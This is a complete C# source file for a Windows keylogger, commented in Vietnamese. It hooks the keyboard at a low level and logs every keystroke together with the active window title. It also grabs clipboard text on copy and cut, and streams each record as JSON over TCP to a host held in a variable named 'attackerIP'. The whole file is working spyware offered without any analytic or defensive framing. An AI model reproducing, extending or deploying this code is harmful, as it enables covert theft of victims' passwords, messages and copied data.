using System;
using System.Diagnostics;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Windows.Forms;

public class KeyLogger {
    private const int WH_KEYBOARD_LL = 13;
    private const int WM_KEYDOWN = 0x0100;
    private const int WM_SYSKEYDOWN = 0x0104;
    private const int WM_KEYUP = 0x0101;
    private const int WM_SYSKEYUP = 0x0105;

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", CharSet = CharSet.Auto)]
    private static extern IntPtr GetForegroundWindow();

    [DllImport("user32.dll", CharSet = CharSet.Auto)]
    private static extern int GetWindowText(IntPtr hWnd, StringBuilder text, int count);

    private static string attackerIP = "192.168.56.2";
    private static int attackerPort = 4446;
    private static LowLevelKeyboardProc _proc = HookCallback;
    private static IntPtr _hookID = IntPtr.Zero;

    private static bool ctrlDown = false;
    private static bool shiftDown = false;

    // Timer để trì hoãn đọc clipboard
    private static System.Windows.Forms.Timer clipboardTimer = null;
    private const int clipboardDelay = 150; // milliseconds

    public static void Start(string ip, int port) {
        attackerIP = ip;
        attackerPort = port;
        _hookID = SetHook(_proc);
        Application.Run();
    }

    public static void Stop() {
        UnhookWindowsHookEx(_hookID);
    }

    private static IntPtr SetHook(LowLevelKeyboardProc proc) {
        using (Process curProcess = Process.GetCurrentProcess())
        using (ProcessModule curModule = curProcess.MainModule) {
            return SetWindowsHookEx(WH_KEYBOARD_LL, proc,
                GetModuleHandle(curModule.ModuleName), 0);
        }
    }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam) {
        if (nCode >= 0) {
            int vkCode = Marshal.ReadInt32(lParam);
            bool isKeyDown = (wParam == (IntPtr)WM_KEYDOWN || wParam == (IntPtr)WM_SYSKEYDOWN);
            bool isKeyUp = (wParam == (IntPtr)WM_KEYUP || wParam == (IntPtr)WM_SYSKEYUP);

            // Cập nhật trạng thái Ctrl và Shift
            if (vkCode == (int)Keys.LControlKey || vkCode == (int)Keys.RControlKey) {
                ctrlDown = isKeyDown;
            }
            if (vkCode == (int)Keys.LShiftKey || vkCode == (int)Keys.RShiftKey) {
                shiftDown = isKeyDown;
            }

            // Chỉ xử lý khi phím được nhấn xuống
            if (isKeyDown) {
                // Tổ hợp Copy/Cut: Ctrl+C, Ctrl+X, Ctrl+Insert
                if (ctrlDown && (vkCode == (int)Keys.C || vkCode == (int)Keys.X || vkCode == (int)Keys.Insert)) {
                    // Hủy timer cũ nếu đang chạy, tránh nhiều timer chồng chéo
                    if (clipboardTimer != null) {
                        clipboardTimer.Stop();
                        clipboardTimer.Dispose();
                    }
                    clipboardTimer = new System.Windows.Forms.Timer();
                    clipboardTimer.Interval = clipboardDelay;
                    clipboardTimer.Tick += (sender, args) => {
                        clipboardTimer.Stop();
                        string clipboardText = ReadClipboard();
                        if (!string.IsNullOrEmpty(clipboardText)) {
                            string json = "{\"time\":\"" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") +
                                          "\",\"wnd\":\"\",\"key\":\"[CLIPBOARD]\",\"shift\":false,\"clipboard\":\"" +
                                          JsonEscape(clipboardText) + "\"}";
                            SendData(json);
                        }
                    };
                    clipboardTimer.Start();
                    // Vẫn cho phép phím lan truyền để thực hiện copy/cut bình thường
                }

                IntPtr hWnd = GetForegroundWindow();
                StringBuilder sb = new StringBuilder(256);
                GetWindowText(hWnd, sb, 256);
                string window = sb.ToString();

                bool caps = Control.IsKeyLocked(Keys.CapsLock);
                bool num = Control.IsKeyLocked(Keys.NumLock);
                string key = KeyToStr(vkCode, shiftDown, caps);

                if (!string.IsNullOrEmpty(key)) {
                    string json = "{\"time\":\"" + DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") +
                                  "\",\"wnd\":\"" + JsonEscape(window) + "\",\"key\":\"" + JsonEscape(key) +
                                  "\",\"shift\":" + shiftDown.ToString().ToLower() +
                                  ",\"caps\":" + caps.ToString().ToLower() +
                                  ",\"num\":" + num.ToString().ToLower() + "}";
                    SendData(json);
                }
            }
        }
        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    private static string ReadClipboard() {
        try {
            if (Clipboard.ContainsText()) {
                return Clipboard.GetText(TextDataFormat.Text);
            }
        } catch { }
        return null;
    }

    private static void SendData(string data) {
        try {
            using (TcpClient client = new TcpClient()) {
                client.Connect(attackerIP, attackerPort);
                using (NetworkStream stream = client.GetStream()) {
                    byte[] bytes = Encoding.UTF8.GetBytes(data + "\n");
                    stream.Write(bytes, 0, bytes.Length);
                }
            }
        } catch { }
    }

    private static string JsonEscape(string s) {
        if (s == null) return "";
        return s.Replace("\\", "\\\\").Replace("\"", "\\\"");
    }

    // Hàm chuyển virtual key thành ký tự, dựa trên trạng thái Shift và CapsLock
    private static string KeyToStr(int vk, bool shift, bool caps) {
        try {
            Keys key = (Keys)vk;
            switch (key) {
                // Các phím điều khiển không tạo ký tự
                case Keys.ControlKey: case Keys.LControlKey: case Keys.RControlKey:
                case Keys.ShiftKey: case Keys.LShiftKey: case Keys.RShiftKey:
                case Keys.Menu: case Keys.LMenu: case Keys.RMenu:
                case Keys.Capital: case Keys.NumLock: case Keys.Scroll:
                    return null;

                // Phím đặc biệt không bị ảnh hưởng bởi Shift
                case Keys.Return: return "[ENTER]";
                case Keys.Tab: return "[TAB]";
                case Keys.Space: return "[SPACE]";
                case Keys.Back: return "[BACKSPACE]";
                case Keys.Delete: return "[DELETE]";
                case Keys.Insert: return "[INSERT]";
                case Keys.Home: return "[HOME]";
                case Keys.End: return "[END]";
                case Keys.PageUp: return "[PAGEUP]";
                case Keys.PageDown: return "[PAGEDOWN]";
                case Keys.Up: return "[UP]";
                case Keys.Down: return "[DOWN]";
                case Keys.Left: return "[LEFT]";
                case Keys.Right: return "[RIGHT]";
                case Keys.Escape: return "[ESC]";
                case Keys.PrintScreen: return "[PRINTSCREEN]";
                case Keys.LWin: case Keys.RWin: return "[WIN]";
                case Keys.Apps: return "[APPS]";

                // Chữ cái A-Z: xử lý CapsLock XOR Shift
                case Keys.A: case Keys.B: case Keys.C: case Keys.D: case Keys.E:
                case Keys.F: case Keys.G: case Keys.H: case Keys.I: case Keys.J:
                case Keys.K: case Keys.L: case Keys.M: case Keys.N: case Keys.O:
                case Keys.P: case Keys.Q: case Keys.R: case Keys.S: case Keys.T:
                case Keys.U: case Keys.V: case Keys.W: case Keys.X: case Keys.Y:
                case Keys.Z:
                    bool upper = caps ^ shift;  // XOR: nếu CapsLock ON và Shift OFF -> hoa; CapsLock ON và Shift ON -> thường
                    return upper ? key.ToString().ToUpper() : key.ToString().ToLower();

                // Hàng phím số (có ký tự đặc biệt khi Shift)
                case Keys.D0: return shift ? ")" : "0";
                case Keys.D1: return shift ? "!" : "1";
                case Keys.D2: return shift ? "@" : "2";
                case Keys.D3: return shift ? "#" : "3";
                case Keys.D4: return shift ? "$" : "4";
                case Keys.D5: return shift ? "%" : "5";
                case Keys.D6: return shift ? "^" : "6";
                case Keys.D7: return shift ? "&" : "7";
                case Keys.D8: return shift ? "*" : "8";
                case Keys.D9: return shift ? "(" : "9";

                // Các phím ký tự khác (theo bàn phím US)
                case Keys.OemMinus:      return shift ? "_" : "-";
                case Keys.Oemplus:       return shift ? "+" : "=";
                case Keys.OemOpenBrackets: return shift ? "{" : "[";
                case Keys.OemCloseBrackets: return shift ? "}" : "]";
                case Keys.OemPipe:       return shift ? "|" : "\\";
                case Keys.OemSemicolon:  return shift ? ":" : ";";
                case Keys.OemQuotes:     return shift ? "\"" : "'";
                case Keys.Oemcomma:      return shift ? "<" : ",";
                case Keys.OemPeriod:     return shift ? ">" : ".";
                case Keys.OemQuestion:   return shift ? "?" : "/";
                case Keys.Oemtilde:      return shift ? "~" : "`";

                // Bàn phím số (NumPad) – không thay đổi theo Shift
                case Keys.NumPad0: return "0";
                case Keys.NumPad1: return "1";
                case Keys.NumPad2: return "2";
                case Keys.NumPad3: return "3";
                case Keys.NumPad4: return "4";
                case Keys.NumPad5: return "5";
                case Keys.NumPad6: return "6";
                case Keys.NumPad7: return "7";
                case Keys.NumPad8: return "8";
                case Keys.NumPad9: return "9";
                case Keys.Decimal: return ".";
                case Keys.Add: return "[NUMPAD+]";
                case Keys.Subtract: return "[NUMPAD-]";
                case Keys.Multiply: return "[NUMPAD*]";
                case Keys.Divide: return "[NUMPAD/]";

                // Phím chức năng
                case Keys.F1: case Keys.F2: case Keys.F3: case Keys.F4:
                case Keys.F5: case Keys.F6: case Keys.F7: case Keys.F8:
                case Keys.F9: case Keys.F10: case Keys.F11: case Keys.F12:
                    return "[" + key.ToString().ToUpper() + "]";

                default:
                    return "[" + key.ToString().ToUpper() + "]";
            }
        } catch {
            return null;
        }
    }
}
